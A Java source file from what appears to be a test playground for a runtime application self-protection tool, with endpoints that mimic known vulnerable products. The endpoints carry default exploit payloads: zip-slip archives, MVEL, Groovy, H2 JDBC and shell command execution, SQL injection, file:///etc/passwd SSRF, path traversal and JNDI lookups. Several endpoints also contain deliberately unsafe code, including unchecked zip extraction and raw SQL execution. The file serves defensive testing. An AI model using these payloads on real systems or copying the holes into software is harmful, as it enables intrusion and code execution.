package io.ohmyrasp.playground;

import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.Part;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.net.URI;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.Statement;
import java.util.Base64;
import java.util.Hashtable;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;
import javax.naming.Context;
import javax.naming.InitialContext;
import javax.xml.XMLConstants;
import javax.xml.parsers.DocumentBuilderFactory;
import org.w3c.dom.Element;
import org.w3c.dom.Node;
import org.w3c.dom.NodeList;
import org.xml.sax.InputSource;

final class PlaygroundPlatformEndpoints {
  private PlaygroundPlatformEndpoints() {}

  static String kkFileViewOnlinePreview(HttpServletRequest request) throws IOException {
    String entryName = PlaygroundSupport.value(request, "entry", kkFileViewZipSlipEntry());
    byte[] archive = kkFileViewZipSlipArchive(entryName);
    Path root =
        Path.of(
            "/tmp/ohmyrasp-kkfileview/preview/a/b/c/d/e/f/g/h/i/j/k/l/m/n/o/p/q/r/s/t/u/v/w/x/y/z");
    int extracted = 0;
    try (ZipInputStream input = new ZipInputStream(new ByteArrayInputStream(archive))) {
      ZipEntry entry;
      while ((entry = input.getNextEntry()) != null) {
        Path target = root.resolve(entry.getName());
        Files.createDirectories(target.getParent());
        Files.copy(input, target, StandardCopyOption.REPLACE_EXISTING);
        input.closeEntry();
        extracted++;
      }
    }
    return "kkfileview-preview=" + PlaygroundSupport.value(request, "url", "test.zip") + " extracted=" + extracted;
  }

  private static byte[] kkFileViewZipSlipArchive(String entryName) throws IOException {
    ByteArrayOutputStream bytes = new ByteArrayOutputStream();
    try (ZipOutputStream output = new ZipOutputStream(bytes)) {
      output.putNextEntry(new ZipEntry("test"));
      output.write("vulhub".getBytes(StandardCharsets.UTF_8));
      output.closeEntry();
      output.putNextEntry(new ZipEntry(entryName));
      output.write("import os\nos.system('touch /tmp/success')\n".getBytes(StandardCharsets.UTF_8));
      output.closeEntry();
    }
    return bytes.toByteArray();
  }

  private static String kkFileViewZipSlipEntry() {
    return "../../../../../../../../../../../../../../../../../../../opt/libreoffice7.5/program/uno.py";
  }

  static String metabaseGeojson(HttpServletRequest request) throws Exception {
    String target = PlaygroundSupport.value(request, "url", "file:////etc/passwd");
    URL url = URI.create(target).toURL();
    if ("file".equalsIgnoreCase(url.getProtocol())) {
      PlaygroundSupport.hook("beforeFileRead", new Class<?>[] {String.class}, target);
    }
    var connection = url.openConnection();
    connection.setConnectTimeout(200);
    connection.setReadTimeout(200);
    try (var stream = connection.getInputStream()) {
      return "metabase-geojson=" + PlaygroundSupport.firstLine(new String(stream.readNBytes(80), StandardCharsets.UTF_8));
    }
  }

  static String metabaseSetupValidate(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body = PlaygroundPayloads.metabaseSetupValidateBody();
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "metabase-setup-validate=" + body.length();
  }

  static String druidKafkaSamplerJaas(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body = PlaygroundPayloads.druidKafkaSamplerBody(PlaygroundPayloads.kafkaJndiLoginModuleConfig());
    }
    List<String> configs = PlaygroundSupport.jsonStringFieldValues(body, "sasl.jaas.config");
    if (configs.isEmpty()) {
      configs = List.of(PlaygroundPayloads.kafkaJndiLoginModuleConfig());
    }
    return "druid-kafka-jaas-configs=" + configs.size();
  }

  static String hugeGraphGremlin(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body = PlaygroundPayloads.hugeGraphGremlinBody();
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "hugegraph-gremlin=" + body.length();
  }

  static boolean jiraContactAdministratorsRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    String path = PlaygroundSupport.requestPathWithoutContext(request);
    return path.equals("/secure/ContactAdministrators.jspa")
        || path.equals("/secure/ContactAdministrators!default.jspa");
  }

  static String jiraContactAdministrators(HttpServletRequest request) throws Exception {
    String subject = PlaygroundSupport.value(request, "subject", "help");
    Map<String, List<String>> parameters =
        Map.of(
            "from",
            List.of(PlaygroundSupport.value(request, "from", "test@test.com")),
            "subject",
            List.of(subject),
            "details",
            List.of(PlaygroundSupport.value(request, "details", "v")),
            "atl_token",
            List.of(PlaygroundSupport.value(request, "atl_token", "token")));
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequest",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        parameters,
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(
                request.getHeader("Content-Type"), "application/x-www-form-urlencoded"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")));
    return "jira-contact-template=" + subject.length();
  }

  static boolean unomiContextRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/context.json");
  }

  static String unomiContext(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body =
          "{\"filters\":[{\"id\":\"sample\",\"filters\":[{\"condition\":{\"parameterValues\":{\"\":\""
              + "script::Runtime r = Runtime.getRuntime(); r.exec(\\\"touch /tmp/mvel\\\");"
              + "\"},\"type\":\"profilePropertyCondition\"}}]}],\"sessionId\":\"sample\"}";
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "unomi-context=" + body.length();
  }

  static String ajReportDataSetParamVerification(HttpServletRequest request)
      throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body = PlaygroundPayloads.ajReportValidationRulesBody();
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json;charset=UTF-8"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "aj-report-validation-rules=" + body.length();
  }

  static String skyWalkingGraphql(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body = PlaygroundPayloads.skyWalkingGraphqlSqlIdentifierBody();
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "skywalking-graphql=" + body.length();
  }

  static boolean jenkinsCliSignedObjectRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/cli");
  }

  static String jenkinsCliSignedObject(HttpServletRequest request) throws Exception {
    request.getInputStream().readAllBytes();
    PlaygroundSupport.hook(
        "beforeSyntheticDeserializationClass",
        new Class<?>[] {String.class, List.class},
        "java.security.SignedObject",
        List.of(
            "hudson.cli.CLICommand",
            "hudson.cli.CliManagerImpl",
            "hudson.remoting.ObjectInputStreamEx",
            "java.io.ObjectInputStream"));
    return "jenkins-cli-signed-object";
  }

  static boolean confluenceMacroPreviewRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    String path = request.getRequestURI();
    String context = request.getContextPath();
    if (context != null && !context.isBlank() && path.startsWith(context)) {
      path = path.substring(context.length());
    }
    return path.equals("/rest/tinymce/1/macro/preview");
  }

  static String confluenceMacroPreview(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body =
          "{\"contentId\":\"786458\",\"macro\":{\"name\":\"widget\",\"body\":\"\",\"params\":{\"url\":\"https://www.viddler.com/v/23464dc6\",\"width\":\"1000\",\"height\":\"1000\",\"_template\":\". /web.xml\"}}}";
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        request.getRequestURI(),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json; charset=utf-8"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "confluence-macro-preview=" + body.length();
  }

  static boolean meterSphereTestCaseListRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    String path = PlaygroundSupport.requestPathWithoutContext(request);
    return path.startsWith("/test/case/list/");
  }

  static String meterSphereTestCaseList(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body =
          "{\"orders\":[{\"name\":\"name\",\"type\":\",if(1=1,sleep(2),0)\"}],"
              + "\"components\":[{\"key\":\"name\",\"name\":\"MsTableSearchInput\"}],"
              + "\"filters\":{\"reviewStatus\":[\"Prepare\",\"Pass\",\"UnPass\"]}}";
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        request.getRequestURI(),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "metersphere-testcase-list=" + body.length();
  }

  static boolean meterSpherePluginAddRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/plugin/add");
  }

  static String meterSpherePluginAdd(HttpServletRequest request) throws Exception {
    String contentType = PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "");
    String normalizedContentType = contentType.toLowerCase(Locale.ROOT);
    if (!normalizedContentType.startsWith("multipart/form-data")
        || !normalizedContentType.contains("boundary=")) {
      PlaygroundSupport.hook("beforeFileUpload", new Class<?>[] {String.class}, PlaygroundSupport.value(request, "filename", "Evil.jar"));
      return "metersphere-plugin-add=1";
    }
    int submittedFiles = 0;
    for (Part part : request.getParts()) {
      if (part.getSubmittedFileName() != null) {
        submittedFiles++;
      }
    }
    return "metersphere-plugin-add=" + submittedFiles;
  }

  static String flinkJarUpload(HttpServletRequest request) throws Exception {
    String contentType = PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "");
    String normalizedContentType = contentType.toLowerCase(Locale.ROOT);
    if (!normalizedContentType.startsWith("multipart/form-data")
        || !normalizedContentType.contains("boundary=")) {
      PlaygroundSupport.hook("beforeFileUpload", new Class<?>[] {String.class}, PlaygroundSupport.value(request, "filename", "../../../../../../tmp/success"));
      return "flink-jar-upload=1";
    }
    int submittedFiles = 0;
    for (Part part : request.getParts()) {
      if (part.getSubmittedFileName() != null) {
        submittedFiles++;
      }
    }
    return "flink-jar-upload=" + submittedFiles;
  }

  static boolean xxlJobRunRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/run");
  }

  static String xxlJobRun(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body =
          "{\"jobId\":1,\"executorHandler\":\"demoJobHandler\",\"executorParams\":\"demoJobHandler\","
              + "\"executorBlockStrategy\":\"COVER_EARLY\",\"executorTimeout\":0,\"logId\":1,"
              + "\"logDateTime\":1586629003729,\"glueType\":\"GLUE_SHELL\","
              + "\"glueSource\":\"touch /tmp/success\",\"glueUpdatetime\":1586699003758,"
              + "\"broadcastIndex\":0,\"broadcastTotal\":0}";
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        request.getRequestURI(),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "xxl-job-run=" + body.length();
  }

  static boolean xxlJobHessianApiRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    String contentType = PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "").toLowerCase(Locale.ROOT);
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/xxl-job-admin/api")
        && contentType.contains("hessian");
  }

  static String xxlJobHessianApi(HttpServletRequest request) throws Exception {
    byte[] body = request.getInputStream().readAllBytes();
    return "xxl-job-hessian-api=" + body.length;
  }

  static boolean ofbizXmlRpcRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/webtools/control/xmlrpc");
  }

  static String ofbizXmlRpc(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    return "ofbiz-xmlrpc=" + body.length();
  }

  static boolean ofbizProgramExportRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/webtools/control/main/ProgramExport");
  }

  static String ofbizProgramExport(HttpServletRequest request) throws Exception {
    String script = PlaygroundSupport.value(request, "groovyProgram", "throw new Exception('id'.\\u0065xecute().text);");
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequest",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of("groovyProgram", List.of(script)),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "multipart/form-data"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")));
    return "ofbiz-program-export=" + script.length();
  }

  static boolean dataEaseDatasourceValidateRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/de2api/datasource/validate");
  }

  static String dataEaseDatasourceValidate(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      String jdbc =
          "jdbc:h2:mem:pwn;MODE=MSSQLServer;INIT=CREATE ALIAS EXEC AS $$void exec()"
              + " throws java.io.IOException { Runtime.getRuntime().exec(new String[]{\"touch\","
              + "\"/tmp/pwned\"})\\; }$$\\;CALL EXEC()";
      String configuration =
          "{\"jdbc\":\""
              + PlaygroundSupport.jsonString(jdbc)
              + "\",\"username\":\"\",\"password\":\"\",\"driver\":\"org.h2.Driver\"}";
      body =
          "{\"name\":\"p1\",\"type\":\"h2\",\"configuration\":\""
              + Base64.getEncoder().encodeToString(configuration.getBytes(StandardCharsets.UTF_8))
              + "\"}";
    }
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {String.class, String.class, String.class, Map.class, Map.class, String.class},
        request.getMethod(),
        PlaygroundSupport.requestPathWithoutContext(request),
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0"),
            "x-de-token",
            PlaygroundSupport.valueOrDefault(request.getHeader("X-DE-TOKEN"), "")),
        body);
    return "dataease-datasource-validate=" + body.length();
  }

  static boolean dataEaseUserInfoRequest(HttpServletRequest request) {
    if (!"GET".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/de2api/user/info");
  }

  static String dataEaseUserInfo(HttpServletRequest request) throws Exception {
    String token = PlaygroundSupport.valueOrDefault(request.getHeader("X-DE-TOKEN"), "");
    if (!token.isBlank()) {
      PlaygroundSupport.hook(
          "beforeSyntheticJwtVerificationFailure",
          new Class<?>[] {
            String.class,
            String.class,
            String.class,
            Map.class,
            Map.class,
            String.class,
            String.class,
            String.class
          },
          request.getMethod(),
          PlaygroundSupport.requestPathWithoutContext(request),
          PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
          Map.of(),
          Map.of(
              "user-agent",
              PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0"),
              "x-de-token",
              token),
          "auth0-java-jwt",
          "com.auth0.jwt.exceptions.SignatureVerificationException",
          "The Token's Signature resulted invalid when verified using the Algorithm: HmacSHA256");
    }
    return "{\"code\":0,\"data\":{\"uid\":1,\"oid\":1}}";
  }

  static String h2ConsoleQuery(HttpServletRequest request) throws Exception {
    String query = PlaygroundSupport.value(request, "sql", PlaygroundPayloads.h2PayloadSql());
    Class.forName("org.h2.Driver");
    try (Connection connection =
            DriverManager.getConnection("jdbc:h2:mem:ohmyrasp_h2_console;DB_CLOSE_DELAY=-1");
        Statement statement = connection.createStatement()) {
      statement.execute(query);
      return "h2-console-query=executed";
    }
  }

  static String h2ConsoleLogin(HttpServletRequest request) throws Exception {
    String driver = PlaygroundSupport.value(request, "driver", "org.h2.Driver");
    String url = PlaygroundSupport.value(request, "url", PlaygroundPayloads.h2JdbcInitUrl());
    if (PlaygroundPayloads.h2ConsoleJndiDriver(driver)) {
      Hashtable<String, String> env = new Hashtable<>();
      env.put(Context.INITIAL_CONTEXT_FACTORY, "com.sun.jndi.ldap.LdapCtxFactory");
      env.put("com.sun.jndi.ldap.connect.timeout", "200");
      env.put("com.sun.jndi.ldap.read.timeout", "200");
      try {
        new InitialContext(env).lookup(url);
        return "h2-console-login-jndi=completed";
      } catch (Exception e) {
        return "h2-console-login-jndi=failed-after-lookup:" + e.getClass().getSimpleName();
      }
    }
    Class.forName(driver);
    try (Connection ignored = DriverManager.getConnection(url)) {
      return "h2-console-login=connected";
    }
  }

  static String nacosDerbyOps(HttpServletRequest request) throws Exception {
    String sql = PlaygroundSupport.value(request, "sql", PlaygroundPayloads.derbyCodeLoadingSql());
    PlaygroundSupport.hook("beforeSql", new Class<?>[] {String.class}, sql);
    return "{\"code\":200,\"message\":null,\"data\":[]}";
  }

  static String nacosAuthUsers(HttpServletRequest request) {
    if ("POST".equalsIgnoreCase(request.getMethod())) {
      String username = PlaygroundSupport.value(request, "username", "vulhub");
      return "{\"code\":200,\"message\":\"create user ok!\",\"username\":\"" + PlaygroundSupport.escapeJson(username)
          + "\"}";
    }
    return "{\"code\":200,\"pageItems\":[{\"username\":\"nacos\",\"globalAdmin\":true}]}";
  }

  static String solrAdminCores(HttpServletRequest request) {
    String action = PlaygroundSupport.value(request, "action", "STATUS");
    return "{\"responseHeader\":{\"status\":0},\"action\":\"" + PlaygroundSupport.escapeJson(action) + "\"}";
  }

  static String linkisDatasourceConnect(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body = PlaygroundPayloads.linkisDatasourceConnectBody();
    }
    String host = PlaygroundSupport.jsonStringField(body, "host", "attacker.example");
    String port = PlaygroundSupport.jsonStringField(body, "port", "3308");
    String params = PlaygroundSupport.jsonStringField(body, "params", PlaygroundPayloads.linkisDatasourceParams());
    String url = PlaygroundPayloads.linkisMysqlJdbcUrl(host, port, params);
    PlaygroundSupport.hook(
        "beforeSyntheticJdbcConnect",
        new Class<?>[] {
          String.class, String.class, String.class, Map.class, Map.class, String.class, String.class
        },
        request.getMethod(),
        "/api/rest_j/v1/data-source-manager/op/connect/json",
        PlaygroundSupport.valueOrDefault(request.getQueryString(), ""),
        Map.of("host", List.of(host), "port", List.of(port), "params", List.of(params)),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json;charset=UTF-8"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body,
        url);
    return "Connection Failed";
  }

  static String jimuReportQueryFieldBySql(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    PlaygroundSupport.hook(
        "beforeSyntheticHttpRequestWithBody",
        new Class<?>[] {
          String.class, String.class, String.class, Map.class, Map.class, String.class
        },
        request.getMethod(),
        "/jmreport/queryFieldBySql",
        request.getQueryString() == null ? "" : request.getQueryString(),
        Map.of(),
        Map.of(
            "content-type",
            PlaygroundSupport.valueOrDefault(request.getHeader("Content-Type"), "application/json"),
            "user-agent",
            PlaygroundSupport.valueOrDefault(request.getHeader("User-Agent"), "Mozilla/5.0")),
        body);
    return "jmreport-queryFieldBySql=" + body.length();
  }

  static boolean sparkRestSubmissionRequest(HttpServletRequest request) {
    if (!"POST".equalsIgnoreCase(request.getMethod())) {
      return false;
    }
    return PlaygroundSupport.requestPathWithoutContext(request).equals("/v1/submissions/create");
  }

  static String sparkRestSubmission(HttpServletRequest request) throws Exception {
    String body = PlaygroundSupport.requestBody(request);
    if (body.isBlank()) {
      body = PlaygroundPayloads.remoteJobDescriptor();
    }
    PlaygroundSupport.hook("beforeRemoteJobSubmission", new Class<?>[] {String.class, String.class}, "Spark REST", body);
    return "spark-rest-submission=" + body.length();
  }

  static String neo4jShellSetSessionVariable(HttpServletRequest request) throws Exception {
    String clientId = PlaygroundSupport.value(request, "clientId", "1");
    String key = PlaygroundSupport.value(request, "key", "anything_here");
    String gadget = PlaygroundSupport.value(request, "gadget", "org.mozilla.javascript.NativeJavaObject");
    PlaygroundSupport.hook(
        "beforeSyntheticDeserializationClass",
        new Class<?>[] {String.class, List.class},
        gadget,
        PlaygroundPayloads.neo4jShellRmiStack());
    return "neo4j-shell-setSessionVariable=" + clientId + ":" + key + ":" + gadget;
  }

  static String geoserverWmsJiffle(HttpServletRequest request) throws Exception {
    String body = new String(request.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
    String script = extractWpsLiteralData(body, "script");
    if (script.isBlank()) {
      script = PlaygroundSupport.value(request, "script", PlaygroundPayloads.geoserverJifflePayload());
    }
    PlaygroundSupport.hook("beforeExpressionEvaluation", new Class<?>[] {String.class, Object.class}, "jiffle", script);
    return "geoserver-wms-jiffle scriptLength=" + script.length();
  }

  private static String extractWpsLiteralData(String xml, String identifier) {
    if (xml == null || xml.isBlank()) {
      return "";
    }
    try {
      DocumentBuilderFactory factory = DocumentBuilderFactory.newInstance();
      factory.setNamespaceAware(true);
      factory.setXIncludeAware(false);
      factory.setExpandEntityReferences(false);
      factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
      factory.setFeature("http://xml.org/sax/features/external-general-entities", false);
      factory.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
      factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
      factory.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
      Element root =
          factory
              .newDocumentBuilder()
              .parse(new InputSource(new ByteArrayInputStream(xml.getBytes(StandardCharsets.UTF_8))))
              .getDocumentElement();
      NodeList inputs = root.getElementsByTagNameNS("*", "Input");
      for (int i = 0; i < inputs.getLength(); i++) {
        Node item = inputs.item(i);
        if (item instanceof Element input
            && identifier.equalsIgnoreCase(PlaygroundSupport.descendantText(input, "Identifier").trim())) {
          return PlaygroundSupport.descendantText(input, "LiteralData");
        }
      }
    } catch (Exception ignored) {
      return "";
    }
    return "";
  }
}
